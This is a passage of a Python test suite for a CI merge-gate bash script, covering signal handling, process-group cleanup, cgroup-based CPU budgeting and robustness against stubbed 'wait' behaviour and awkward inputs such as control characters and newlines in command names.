    return state == "Z"


@contextlib.contextmanager
def orphans_stay_zombies():
    """Inside: an orphaned descendant of this process is reparented to it and, once dead, stays a zombie (this
    process waits for none of them), as under a first process that reaps nothing: the CI job container. Linux's
    PR_SET_CHILD_SUBREAPER; the zombies end with this process."""
    import ctypes
    libc = ctypes.CDLL(None, use_errno=True)
    assert libc.prctl(36, 1, 0, 0, 0) == 0, os.strerror(ctypes.get_errno())  # PR_SET_CHILD_SUBREAPER
    try:
        yield
    finally:
        libc.prctl(36, 0, 0, 0, 0)


def gone_soon(pid, seconds=5):
    """gone(), allowing for the moment between KILL and the process's end (the gate exits right after sending it)."""
    deadline = time.monotonic() + seconds
    while not gone(pid):
        if time.monotonic() > deadline:
            return False
        time.sleep(0.05)
    return True


def wait_for(path, seconds=30):
    deadline = time.monotonic() + seconds
    while not (path.exists() and path.read_text().strip()):
        assert time.monotonic() < deadline, f"{path} never appeared"
        time.sleep(0.05)
    return int(path.read_text())


def check_gate_stop(tmp: Path):
    """TASK-112 review: after a failure a stopped step's process group gets KILL when the grace period ends, even when
    its leader is already gone (a child that ignores TERM); INT or TERM to the gate stops every running step."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-stop"
    write_files(repo, toy_gate_files(marks) | {"Makefile": CONCURRENT_MAKEFILE, ".forgejo/workflows/validate.yml":
                CONCURRENT_VALIDATE.format(marks=marks, middle=concurrent_steps(("stubborn", "0"), ("fail", "1")))})
    git(repo, env, "init", "-q")
    commit_all(repo, env, "toy: a stubborn check beside a failing one")
    gate = repo / "scripts/merge-gate.sh"
    start = time.monotonic()
    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="2", MERGE_GATE_STOP_GRACE="2"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and time.monotonic() - start < 30, out
    assert re.search(r"^merge-gate: cancel  4/\d+ validate\.yml: stubborn \(stopped after ", out, re.M), out
    assert gone_soon(int((marks / "stubborn.pid").read_text())), "the child that ignores TERM is killed when the gate returns"

    # KILL goes only to stopped groups still alive (a gone group's id may be reused): kill_stopped as the gate defines
    # it, with every kill logged, on one live group and one that has ended.
    text = gate.read_text()
    functions = text[text.index("groups_alive() {"):text.index("\non_signal() {")]
    live = subprocess.Popen(["setsid", "sleep", "60"])
    ended = subprocess.Popen(["setsid", "true"])
    ended.wait()
    try:
        probe = run(["bash", "-c", 'set -euo pipefail\nkill() { echo "kill $*" >> "$LOG"; builtin kill "$@"; }\n'
                     'us_now() { local t=${EPOCHREALTIME//[.,]/}; echo $((10#$t)); }\n' + functions +
                     f'\nstop_grace=0 stop_at=0 stop_groups=({ended.pid} {live.pid})\nkill_stopped\n'],
                    tmp, dict(env, LOG=str(tmp / "kills.log")))
        assert probe.returncode == 0, probe.stderr
        kills = (tmp / "kills.log").read_text().splitlines()
        assert f"kill -KILL -- -{live.pid}" in kills and f"kill -KILL -- -{ended.pid}" not in kills, kills
        assert live.wait(timeout=10) == -signal.SIGKILL
    finally:
        with contextlib.suppress(ProcessLookupError):
            live.kill()

    # Two steps that fail on their own while the gate cannot reap (stopped): both are reported as FAIL with their output,
    # in the plan's order; neither is called cancelled (it was sent TERM after it had already exited with 2).
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("failone", "1"), ("failtwo", "1")))})
    commit_all(repo, env, "toy: two failing checks")
    with contextlib.suppress(FileNotFoundError):
        (marks / "times").unlink()
    gate_process = subprocess.Popen(["bash", str(gate), ".", "HEAD"], cwd=repo, text=True, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, env=dict(env, MERGE_GATE_JOBS="2"))

    def marked(*words, seconds=30):
        deadline = time.monotonic() + seconds
        while not all(w in ((marks / "times").read_text() if (marks / "times").exists() else "") for w in words):
            assert time.monotonic() < deadline, f"never marked: {words}"
            time.sleep(0.05)

    marked("start failone", "start failtwo")
    gate_process.send_signal(signal.SIGSTOP)
    try:
        marked("exit failone", "exit failtwo")
        time.sleep(0.5)
    finally:
        gate_process.send_signal(signal.SIGCONT)
    out, _ = gate_process.communicate(timeout=60)
    assert gate_process.returncode == 1, out
    fails = re.findall(r"^merge-gate: FAIL step (\d+)/\d+ validate\.yml: (\w+) \(exit 2, ", out, re.M)
    assert fails == [("4", "failone"), ("5", "failtwo")], out
    assert out.count("Error 3") == 2 and not re.search(r"^merge-gate: cancel +[45]/", out, re.M), out

    # TERM to the gate while it waits out the grace period after a failure (every leader reaped, a child that ignores
    # TERM still alive): the child still gets KILL before the gate exits.
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("stubborn", "0"), ("fail", "1")))})
    commit_all(repo, env, "toy: a stubborn check beside a failing one, again")
    for name in ("stubborn.pid", "times"):
        with contextlib.suppress(FileNotFoundError):
            (marks / name).unlink()
    # The killed child is an orphan by then (its leader is gone). Where nothing reaps orphans it stays a zombie, and a
    # gate that takes a group of zombies for a live one waits out the grace period (60 s here) instead of exiting:
    # CI's Validate on 2026-12-07, in its job container. The same condition here, on any host.
    with orphans_stay_zombies():
        gate_process = subprocess.Popen(["bash", str(gate), ".", "HEAD"], cwd=repo, text=True, stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, env=dict(env, MERGE_GATE_JOBS="2", MERGE_GATE_STOP_GRACE="60"))
        stubborn = wait_for(marks / "stubborn.pid")
        marked("exit fail")
        time.sleep(1.5)  # the failure is reaped, the stubborn leader too; the gate waits for the stopped group
        assert gate_process.poll() is None and not gone(stubborn), "the gate is in its grace period"
        gate_process.send_signal(signal.SIGTERM)
        out, _ = gate_process.communicate(timeout=30)
        assert gate_process.returncode == 143 and "merge-gate: interrupted (TERM)" in out, out
        assert gone_soon(stubborn), "the child that ignores TERM is killed even when the signal comes during the grace period"
        assert Path(f"/proc/{stubborn}/stat").read_text().rsplit(")", 1)[1].split()[0] == "Z", "it stayed a zombie: the case is the one meant"
    # This test's own sleeps only (the machine is shared: another account's processes are neither ours nor readable).
    naps = run(["pgrep", "-u", str(os.getuid()), "-f", "-x", "sleep 60"], tmp, env, check=False).stdout.split()
    ours = []
    for nap in naps:
        with contextlib.suppress(OSError):  # gone since pgrep, or not readable
            if f"MERGE_GATE_TMPDIR={tmp}\0".encode() in Path(f"/proc/{nap}/environ").read_bytes():
                ours.append(nap)
    assert not ours, "the watchdog's sleep ends with the watchdog"

    # A signal to the gate (Ctrl-C in local mode, or TERM): every running step is stopped, the gate says so and exits.
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=concurrent_steps(("stubborn", "0"), ("long", "120")))})
    commit_all(repo, env, "toy: a stubborn check beside a long one")
    for signal_number, code, word in ((signal.SIGINT, 130, "INT"), (signal.SIGTERM, 143, "TERM")):
        (marks / "stubborn.pid").unlink()
        with contextlib.suppress(FileNotFoundError):
            (marks / "times").unlink()
        gate_process = subprocess.Popen(["bash", str(gate), ".", "HEAD"], cwd=repo, text=True, stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, env=dict(env, MERGE_GATE_JOBS="2", MERGE_GATE_STOP_GRACE="2"))
        stubborn = wait_for(marks / "stubborn.pid")
        deadline = time.monotonic() + 30
        while "start long" not in ((marks / "times").read_text() if (marks / "times").exists() else ""):
            assert time.monotonic() < deadline, "the long check never started"
            time.sleep(0.05)
        _, _, pids = intervals(marks)
        gate_process.send_signal(signal_number)
        out, _ = gate_process.communicate(timeout=30)
        assert gate_process.returncode == code and f"merge-gate: interrupted ({word}): the running steps were stopped" in out, out
        assert gone_soon(stubborn) and gone_soon(pids["long"]), f"{word}: every running step is stopped"
    for kept in tmp.glob("merge-gate.*"):
        shutil.rmtree(kept)


def check_gate_signals(tmp: Path):
    """TASK-112 review: what a step runs starts with the signal dispositions CI gives it (SIGINT, SIGQUIT, SIGPIPE not
    ignored; read by a program of the step: bash ignores SIGQUIT in itself, never in what it starts),
    alone or beside others (bash starts background commands with SIGINT and SIGQUIT ignored, and that survives exec)."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-signals"
    write_files(repo, toy_gate_files(marks, body='grep "^SigIgn:" /proc/self/status >> "$MARKS/sigign"'))
    git(repo, env, "init", "-q")
    commit_all(repo, env, "toy: a step that reports its ignored signals")
    for jobs in ("1", "2"):
        with contextlib.suppress(FileNotFoundError):
            (marks / "sigign").unlink()
        result = run(["bash", str(repo / "scripts/merge-gate.sh"), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS=jobs),
                     check=False)
        assert result.returncode == 0, result.stdout + result.stderr
        mask = int((marks / "sigign").read_text().split()[1], 16)
        for number in (signal.SIGINT, signal.SIGQUIT, signal.SIGPIPE):
            assert not mask & (1 << (number - 1)), f"jobs={jobs}: {signal.Signals(number).name} is ignored in the step"


def check_gate_budget(tmp: Path):
    """TASK-118: one bound for the parallelism nested inside the gate. The gate derives the CPUs it may use (its
    processors, lowered by the tightest cpu.max of its cgroup and the parents it sees; an inherited TEST_JOBS caps them),
    the concurrent steps (MERGE_GATE_JOBS by hand, else at most 4 and never more than the CPUs) and exports TEST_JOBS =
    CPUs / jobs (at least 1) to every step: jobs x TEST_JOBS <= CPUs whenever the jobs are not set above the CPUs."""
    env = {k: v for k, v in toy_env(tmp).items() if k != "TEST_JOBS"}  # this test may itself run inside a gate
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-budget"
    write_files(repo, toy_gate_files(marks, body='echo "$TEST_JOBS" >> "$MARKS/test_jobs"'))
    git(repo, env, "init", "-q")
    commit_all(repo, env, "toy: a step that reports the bound it was given")
    cgroup = (Path("/proc/self/cgroup").read_text().split("0::", 1) + [""])[1].strip().strip("/")
    processors = len(os.sched_getaffinity(0))

    def gate(root: Path, **extra) -> tuple[str, str]:
        with contextlib.suppress(FileNotFoundError):
            (marks / "test_jobs").unlink()
        result = run(["bash", str(repo / "scripts/merge-gate.sh"), ".", "HEAD"], repo,
                     dict(env, MERGE_GATE_CGROUP_ROOT=str(root), **extra), check=False)
        out = result.stdout + result.stderr
        assert result.returncode == 0, out
        line = re.search(r"^merge-gate: budget (cpus=\d+ jobs=\d+ test_jobs=\d+) source=(\S+)$", out, re.M)
        assert line, out
        # What the step saw is what the gate printed.
        assert f"test_jobs={(marks / 'test_jobs').read_text().split()[0]} " in line.group(1) + " ", (line.group(1), out)
        return line.group(1), line.group(2)

    # Without a CPU limit: the processors (affinity), at most 4 jobs, the rest shared out.
    jobs = min(4, processors)
    assert gate(tmp / "no-cgroup") == (f"cpus={processors} jobs={jobs} test_jobs={max(1, processors // jobs)}", "processors")
    # A unit's CPUQuota=500% (cpu.max of the gate's own cgroup): 5 CPUs, 4 jobs of 1 worker each.
    limited = tmp / "cgroup-root"
    (limited / cgroup).mkdir(parents=True)
    (limited / cgroup / "cpu.max").write_text("500000 100000\n")
    if processors >= 5:
        assert gate(limited) == ("cpus=5 jobs=4 test_jobs=1", f"cpu.max_of_/{cgroup}")
        # MERGE_GATE_JOBS by hand: it stands; the workers per step follow it (5 / 2), and above the CPUs they are 1.
        assert gate(limited, MERGE_GATE_JOBS="2")[0] == "cpus=5 jobs=2 test_jobs=2"
        assert gate(limited, MERGE_GATE_JOBS="8")[0] == "cpus=5 jobs=8 test_jobs=1"
    # A parent's limit counts too (a slice's, a container's at the root of its namespace), the tightest wins, and a
    # fraction of a CPU rounds down, never below 1.
    (limited / cgroup / "cpu.max").write_text("max 100000\n")
    (limited / "cpu.max").write_text("250000 100000\n")
    expected = min(2, processors)
    assert gate(limited) == (f"cpus={expected} jobs={expected} test_jobs=1",
                             "cpu.max_of_/" if expected == 2 else "processors")
    (limited / "cpu.max").write_text("50000 100000\n")
    assert gate(limited)[0] == "cpus=1 jobs=1 test_jobs=1"
    # An inherited TEST_JOBS (this gate runs inside a step of another one) caps the CPUs.
    (limited / "cpu.max").unlink()
    assert gate(limited, TEST_JOBS="1") == ("cpus=1 jobs=1 test_jobs=1", "TEST_JOBS_handed_down")
    for bad in ("0", "x", "-1"):
        result = run(["bash", str(repo / "scripts/merge-gate.sh"), ".", "HEAD"], repo, dict(env, TEST_JOBS=bad), check=False)
        assert result.returncode == 2 and "TEST_JOBS must be a number" in result.stderr, (bad, result.stderr)
    # The parser's arithmetic on its own (the formula of the report and of tests/fixtures/budget.py).
    steps = load_steps_module()
    for cpus, by_hand, expected in ((12, None, (4, 3)), (5, None, (4, 1)), (2, None, (2, 1)), (1, None, (1, 1)),
                                    (5, 2, (2, 2)), (5, 8, (8, 1)), (12, 1, (1, 12))):
        assert steps.budget(cpus, by_hand) == expected, (cpus, by_hand)
        jobs, per_step = expected
        assert jobs * per_step <= cpus or per_step == 1
    # granted_cpus itself on a 2-CPU machine (CI's runner) and a 12-CPU one, whatever this host has (review, minor 6):
    # the processors faked, the cgroups a fake tree. The unit's own cpu.max, a parent's, the tightest, a fraction, a cap.
    fake = tmp / "fake-cgroup-root"
    unit = "/dokulab.slice/merge-gate-x.service"
    (fake / unit.strip("/")).mkdir(parents=True)

    def granted(processors, own, parent, cap=None):
        (fake / unit.strip("/") / "cpu.max").write_text(own + "\n")
        (fake / "dokulab.slice/cpu.max").write_text(parent + "\n")
        with mock.patch.object(steps.os, "sched_getaffinity", lambda _pid: set(range(processors))):
            return steps.granted_cpus(cgroup=unit, root=fake, cap=cap)

    own_source, parent_source = f"cpu.max of {unit}", "cpu.max of /dokulab.slice"
    assert granted(2, "100000 100000", "max 100000") == (1, own_source)
    assert granted(2, "150000 100000", "max 100000") == (1, own_source), "a fraction rounds down"
    assert granted(2, "500000 100000", "max 100000") == (2, "processors"), "a quota above the processors does not count"
    assert granted(12, "500000 100000", "max 100000") == (5, own_source)
    assert granted(12, "max 100000", "400000 100000") == (4, parent_source)
    assert granted(12, "300000 100000", "400000 100000") == (3, own_source), "the tightest wins"
    assert granted(12, "500000 100000", "200000 100000") == (2, parent_source)
    assert granted(12, "50000 100000", "max 100000") == (1, own_source), "never below 1"
    assert granted(12, "500000 100000", "max 100000", cap=2) == (2, "TEST_JOBS handed down")
    assert granted(2, "max 100000", "max 100000", cap=8) == (2, "processors"), "a cap above the CPUs does not raise them"


def check_budget_fixture(tmp: Path):
    """tests/fixtures/budget.py on its own (review, minor 6): TEST_JOBS when set (most does not lower it), else half the
    granted CPUs at most `most`; never more than the cases, never below 1; its CPUs are the gate parser's."""
    spec = importlib.util.spec_from_file_location("budget_fixture_under_test", ROOT / "tests/fixtures/budget.py")
    budget = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(budget)
    steps = load_steps_module()
    with mock.patch.dict(os.environ, {}, clear=False):
        os.environ.pop("TEST_JOBS", None)
        assert budget.granted_cpus() == steps.granted_cpus()[0]
        for granted, cases, most, expected in ((12, 100, None, 6), (12, 100, 4, 4), (12, 3, None, 3), (12, 0, None, 1),
                                               (2, 100, None, 1), (1, 100, None, 1), (5, 100, None, 2), (12, 100, 1, 1)):
            with mock.patch.object(budget, "granted_cpus", lambda: granted):
                assert budget.jobs(cases, most) == expected, (granted, cases, most)
        with mock.patch.object(budget, "granted_cpus", lambda: 12):
            for given, cases, most, expected in (("1", 100, None, 1), ("3", 100, None, 3), ("3", 2, None, 2),
                                                 ("3", 100, 1, 3), ("0", 100, None, 1), ("-2", 100, None, 1)):
                os.environ["TEST_JOBS"] = given
                assert budget.jobs(cases, most) == expected, (given, cases, most)


# Seams for check_gate_collect: bash imports an exported function, and a function named like a builtin is called
# before it. No switch of the gate's is involved: what the gate does with `wait` is what it does with bash's own.
# Every seam answers `wait -n` with 127, as bash 5.2 at its worst (it hands out no child that ended while the shell
# ran a foreground command): the gate does not call it (checked in the text). What no seam proves: how 5.2 itself
# keeps a reaped child's status for `wait <pid>`, reads /proc, times `read -t` or ends at a failed $(<file); only a
# run under 5.2 does (CI's image, or python:3.13-bookworm: a fresh clone mounted read-only, copied to a root-owned
# /workspace, a venv with pyyaml, a first process that reaps nothing, then this file).
# A `wait <pid>` that collects the child and then complains as bash does for a pid it does not know (control
# characters in it): the gate must fail with the step's number and the text cleaned.
WAIT_NOT_A_CHILD = ('if [ "${1-}" = -n ]; then return 127; fi; '
                    'if [ $# = 1 ] && [ -e "$WAIT_BREAK" ]; then builtin wait "$1"; '
                    'printf "bash: wait: pid %s is not a child of this shell\\033[2J\\a\\n" "$1" >&2; return 127; fi; '
                    'builtin wait "$@"')
# What bash itself writes at `wait <pid>` for a child ended by a signal it does not handle: its job notice, on the same
# stderr as wait's complaints, with the child's own status (above 128). It is no lost status.
WAIT_NOTICE = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
               'if [ $# = 1 ] && [ $rc -gt 128 ]; then '
               'printf "merge-gate.sh: line 9: %s Killed   ( exec step )\\n" "$1" >&2; fi; return $rc')
# Another child's notice where wait's complaints go, after a step's own 127 (its command not found): no line names the
# waited pid, so the step keeps its status and its output (gate review round 2, minor 1).
WAIT_OTHER_NOTICE = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
                     'if [ $# = 1 ] && [ $rc = 127 ]; then '
                     'printf "merge-gate.sh: line 9: 4%s Killed   ( exec other )\\n" "$1" >&2; fi; return $rc')
# A writer that keeps wait's error output growing (a step of the same account can reach the descriptor through /proc):
# here wait writes more lines than the gate reads (minor 2).
WAIT_FLOOD = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
              'if [ $# = 1 ]; then for n in $(seq 1 40); do echo "noise $n" >&2; done; fi; return $rc')
# The same without a newline: one line of 40 000 bytes (nit 4: the reads are bounded in bytes too).
WAIT_FLOOD_ONE_LINE = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
                       'if [ $# = 1 ]; then head -c 40000 /dev/zero | tr "\\0" x >&2; fi; return $rc')
# Another child's notice whose line number is the waited pid (nit 5: small pids under PrivatePIDs): no lost status.
WAIT_LINE_NUMBER = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
                    'if [ $# = 1 ] && [ $rc = 127 ]; then '
                    'printf "merge-gate.sh: line %s: 4%s Killed   ( exec other )\\n" "$1" "$1" >&2; fi; return $rc')
# 25 notices from one wait (nit 6: a mass cancel with several steps running): within 20 + 2 per job, not "growing".
WAIT_NOTICES = ('if [ "${1-}" = -n ]; then return 127; fi; builtin wait "$@"; rc=$?; '
                'if [ $# = 1 ]; then for n in $(seq 1 25); do echo "merge-gate.sh: line 9: 9$n Terminated" >&2; done; fi; return $rc')
TOGETHER_MAKEFILE = CONCURRENT_MAKEFILE + """\
# Steps that end in the same instant: each says it started, then waits for the file the test creates once all three
# run (no clock: a loaded runner only delays it); "oom" kills its own process group as the kernel's OOM killer would
# (exit 137, never sent by the gate).
together-%-check:
\t@echo "$*" >> "$(MARKS)/together"; while [ ! -e "$(MARKS)/go" ]; do sleep 0.01; done; \\
\t  if [ "$*" = oom ]; then kill -KILL 0; fi
"""
# A step whose leader runs under a command name with a newline in it (the name is the candidate's to choose): the
# gate reads /proc/<pid>/stat of its steps and of every process when it watches stopped groups.
NEWLINE_STEP = """\
      - name: newline
        run: |
          p="$MARKS/sl$(printf '\\nx')"
          printf '#!/bin/sh\\nsleep 0.5\\n' > "$p"
          chmod +x "$p"
          exec "$p"
"""
TOGETHER_STEPS = "\n".join(f"      - name: together-{n}\n        run: make together-{n}-check" for n in ("a", "oom", "b"))


def check_gate_review_points(tmp: Path):
    """The round-2 review of the collection (TASK-112): a step's own 127 beside another child's notice is that step's
    FAIL; wait's error output that keeps growing ends the gate; the watchdog never takes the pid of a step not
    collected yet; a watchdog whose start could not be read is still stopped; an unreadable entry ends a step only when
    it is another account's process."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-review"
    missing = "      - name: missing\n        run: no-such-command-for-the-gate\n"
    write_files(repo, toy_gate_files(marks) | {"Makefile": CONCURRENT_MAKEFILE, ".forgejo/workflows/validate.yml":
                CONCURRENT_VALIDATE.format(marks=marks, middle=missing)})
    git(repo, env, "init", "-q")
    commit_all(repo, env, "toy: a step whose command does not exist")
    gate = repo / "scripts/merge-gate.sh"

    # Minor 1: the step's own 127 with another child's notice from wait: FAIL with its output, nothing lost.
    result = run(["bash", str(gate), ".", "HEAD"], repo,
                 dict(env, **{"BASH_FUNC_wait%%": f"() {{ {WAIT_OTHER_NOTICE}; }}"}), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and re.search(r"^merge-gate: FAIL step 4/\d+ validate\.yml: missing \(exit 127, ", out, re.M), out
    assert "no-such-command-for-the-gate" in out and "lost the exit status" not in out, out
    for kept in tmp.glob("merge-gate.*"):
        shutil.rmtree(kept)

    # Minor 2: more lines than the gate reads: it stops, saying so, and never prints PASS. Nit 4: the same for one
    # line without a newline (bounded in bytes).
    for flood in (WAIT_FLOOD, WAIT_FLOOD_ONE_LINE):
        result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="4", **{"BASH_FUNC_wait%%": f"() {{ {flood}; }}"}),
                     check=False)
        out = result.stdout + result.stderr
        assert result.returncode == 1 and re.search(r"^merge-gate: FAIL: wait's error output after step \d+ keeps growing", out, re.M), out
        assert "PASS" not in out, out
        for kept in tmp.glob("merge-gate.*"):
            shutil.rmtree(kept)

    # Nit 5: the waited pid only as another notice's line number: the step's own 127, nothing lost. Nit 6: 25 notices
    # from one wait with 4 jobs: within the bound, the step's own failure is reported.
    for notice in (WAIT_LINE_NUMBER, WAIT_NOTICES):
        result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="4", **{"BASH_FUNC_wait%%": f"() {{ {notice}; }}"}),
                     check=False)
        out = result.stdout + result.stderr
        assert result.returncode == 1 and re.search(r"^merge-gate: FAIL step 4/\d+ validate\.yml: missing \(exit 127, ", out, re.M), out
        assert "lost the exit status" not in out and "keeps growing" not in out, out
        for kept in tmp.glob("merge-gate.*"):
            shutil.rmtree(kept)

    text = gate.read_text()
    collection = text[text.index("proc_start() {"):text.index("\n# What wait writes")]
    stopping = text[text.index("stop_running() {"):text.index("\n# Alive:")]
    prelude = ('set -euo pipefail\nus_now() { local t=${EPOCHREALTIME//[.,]/}; echo $((10#$t)); }\n'
               'give_up() { echo "GAVE UP: $1"; exit 3; }\ndeclare -A pid_index=() termed=() started=()\n'
               'stop_groups=() stop_grace=0 watchdog="" watchdog_started=""\n')

    # Nit 3: the watchdog started under the pid of a step not collected yet is refused, as a step is. Every pid that
    # comes next is registered as a step's (kill is a stub: nothing outside the test is signalled). The probe learns
    # the next pid from a child of its own, never from /proc/sys: the gate's unit (ProcSubset=pid) hides it. pid_max is
    # unknown there too, so the lowest pids are registered as well, where the numbers start again after a wrap.
    upcoming = ': & last=$!; wait "$last"\n' \
               'for ((n = 1; n <= 3000; n++)); do pid_index[$((last + n))]=7; pid_index[$((n + 1))]=7; done\n'
    # Up to three tries: on a loaded machine other processes can take more pids than the window between the probe's
    # own child and the watchdog's fork; a missed window prints "no refusal" (never a false pass of the refusal).
    for _attempt in range(3):
        probe = run(["bash", "-c", prelude + "kill() { :; }\n" + collection + "\n" + stopping +
                     f"\n{upcoming}stop_running\necho no refusal\n"], tmp, env, check=False)
        if probe.returncode == 3:
            break
    assert probe.returncode == 3 and "GAVE UP: the watchdog was started under the pid of step 7" in probe.stdout, \
        probe.stdout[-500:] + probe.stderr[-500:]

    # Nit 4: a watchdog whose start time could not be read is stopped while it is the gate's live child; one whose
    # recorded start differs (another process under the pid) is not.
    probe = run(["bash", "-c", prelude + collection + "\nsleep 60 & watchdog=$!\n"
                 'watchdog_started=""\nstop_watchdog\nrc=0; wait "$watchdog" || rc=$?; echo "unread $rc"\n'
                 'sleep 60 & watchdog=$!\nwatchdog_started="1:1"\nstop_watchdog\n'
                 'proc_start "$watchdog"; echo "other ${REPLY%% *}"; kill "$watchdog"\n'], tmp, env, check=False)
    assert probe.returncode == 0 and "unread 143" in probe.stdout and re.search(r"^other [RS]$", probe.stdout, re.M), \
        probe.stdout + probe.stderr

    # Nit 5: an entry that is there but cannot be read (proc_start leaves REPLY empty): the gate's own process is asked
    # again (not ended), another account's (kill -0 refused) has ended. The other account's process is a second child
    # of the probe whose kill -0 a stub refuses: who owns pid 1 differs between CI, a worker and the gate's unit
    # (PrivatePIDs=yes: the gate itself, as claude-gate).
    probe = run(["bash", "-c", prelude + collection + "\nproc_start() { REPLY=\"\"; }\nsleep 60 & own=$!\nsleep 60 & other=$!\n"
                 'kill() { if [[ $1 == -0 && $2 == "$other" ]]; then return 1; fi; builtin kill "$@"; }\n'
                 'started[$own]="x"\nif step_ended "$own"; then echo "own ended"; else echo "own running"; fi\n'
                 'started[$other]="x"\nif step_ended "$other"; then echo "other ended"; else echo "other running"; fi\n'
                 'builtin kill "$own" "$other"\n'], tmp, env, check=False)
    assert probe.returncode == 0 and "own running" in probe.stdout, probe.stdout + probe.stderr
    assert "other ended" in probe.stdout, probe.stdout


def check_gate_collect(tmp: Path):
    """TASK-112, bash 5.2: the gate never depends on which child `wait -n` hands out. Steps that end in the same instant
    are each recorded with their own exit status; a step that failed on its own (137, not sent by the gate) is a FAIL
    and the first failure, never "cancelled" by a later one; fail-fast still holds; a `wait` that loses a status fails
    the gate with the step's number and clean text. Run with bash's own `wait` and with one that writes bash's notice for a killed child beside its status."""
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-collect"
    write_files(repo, toy_gate_files(marks) | {"Makefile": TOGETHER_MAKEFILE, ".forgejo/workflows/validate.yml":
                CONCURRENT_VALIDATE.format(marks=marks, middle=TOGETHER_STEPS)})
    git(repo, env, "init", "-q")
    commit_all(repo, env, "toy: three checks that end together, one killed")
    gate = repo / "scripts/merge-gate.sh"
    assert "wait -n" not in "\n".join(line for line in gate.read_text().splitlines() if not line.lstrip().startswith("#")), \
        "the gate does not use wait -n"
    # bash 5.2 ends the shell when $(<file) cannot open its file, even inside a condition (5.3 returns the failure):
    # the gate reads a file that may be gone (/proc/<pid>/stat) with `read`, and $(<...) only for its own plan.
    assert all("$plan/sha" in line for line in gate.read_text().splitlines() if "$(<" in line and not line.lstrip().startswith("#")), \
        "the gate reads no file that may be missing with $(<file)"
    # Twice: with bash's own wait, and with one that also writes bash's notice for a killed child where wait's
    # complaints go (bash 5.3 does at times, 2026-12-07): the step keeps its own 137, nothing is "lost".
    for name, function in (("bash", None), ("a signal notice from wait", WAIT_NOTICE)):
        run_env = dict(env, MERGE_GATE_JOBS="4")
        if function:
            run_env["BASH_FUNC_wait%%"] = f"() {{ {function}; }}"
        for mark in ("together", "go"):
            with contextlib.suppress(FileNotFoundError):
                (marks / mark).unlink()
        gate_process = subprocess.Popen(["bash", str(gate), ".", "HEAD"], cwd=repo, text=True, stdout=subprocess.PIPE,
                                        stderr=subprocess.STDOUT, env=run_env)
        deadline = time.monotonic() + 120
        while sorted((marks / "together").read_text().split() if (marks / "together").exists() else []) != ["a", "b", "oom"]:
            assert time.monotonic() < deadline and gate_process.poll() is None, "the three steps never ran together"
            time.sleep(0.05)
        (marks / "go").write_text("")
        out, _ = gate_process.communicate(timeout=120)
        assert gate_process.returncode == 1, (name, out)
        # a and b end 0 in the same instant, or a few milliseconds after oom: then the gate's TERM for oom's failure
        # may reach them first, and "cancel ... stopped" is right. Either way each has a result of its own.
        for step in ("4/9 validate\\.yml: together-a", "6/9 validate\\.yml: together-b"):
            assert re.search(rf"^merge-gate: (ok    {step} |cancel  {step} \(stopped after )", out, re.M), (name, step, out)
        assert re.search(r"^merge-gate: FAIL step 5/9 validate\.yml: together-oom \(exit 137, ", out, re.M), (name, out)
        assert out.count("merge-gate: FAIL step") == 1, (name, out)
        assert re.search(r"^merge-gate: cancel  7/9 validate\.yml: after \(not started: step 5 failed\)$", out, re.M), (name, out)
        assert "cancel  5/" not in out and "lost" not in out, (name, out)
        for kept in tmp.glob("merge-gate.*"):
            shutil.rmtree(kept)

    # A `wait <pid>` that says the step is not its child: the gate fails, naming the step, the text without control
    # characters.
    (tmp / "break").write_text("")
    (marks / "go").write_text("")
    result = run(["bash", str(gate), ".", "HEAD"], repo, dict(env, MERGE_GATE_JOBS="4", WAIT_BREAK=str(tmp / "break"),
                                                               **{"BASH_FUNC_wait%%": f"() {{ {WAIT_NOT_A_CHILD}; }}"}), check=False)
    out = result.stdout + result.stderr
    found = re.search(r"^merge-gate: FAIL: lost the exit status of step (\d+): wait says '(.*)'$", out, re.M)
    assert result.returncode == 1 and found, out
    assert found.group(2) == f"bash: wait: pid {found.group(2).split()[3]} is not a child of this shell[2J", found.group(2)
    assert "PASS" not in out and "\x1b" not in out and "\a" not in out, out
    # The descriptor for wait's complaints (and the nap FIFO) has no name left in the work directory, which the steps
    # can write: nothing there for a step to replace by a link.
    kept = list(tmp.glob("merge-gate.*"))
    assert len(kept) == 1 and not [e for e in kept[0].iterdir() if e.name.startswith(("wait", "nap"))], \
        sorted(e.name for e in kept[0].iterdir())
    for kept in tmp.glob("merge-gate.*"):
        shutil.rmtree(kept)

    # A step under a command name with a newline: collected like any other (the whole stat file is read, the fields
    # counted from after the name), also beside a failure, when the gate reads every process's entry.
    write_files(repo, {".forgejo/workflows/validate.yml": CONCURRENT_VALIDATE.format(
        marks=marks, middle=NEWLINE_STEP + concurrent_steps(("stubborn", "0"), ("fail", "1")))})
    commit_all(repo, env, "toy: a step under a command name with a newline, then a stubborn check beside a failing one")
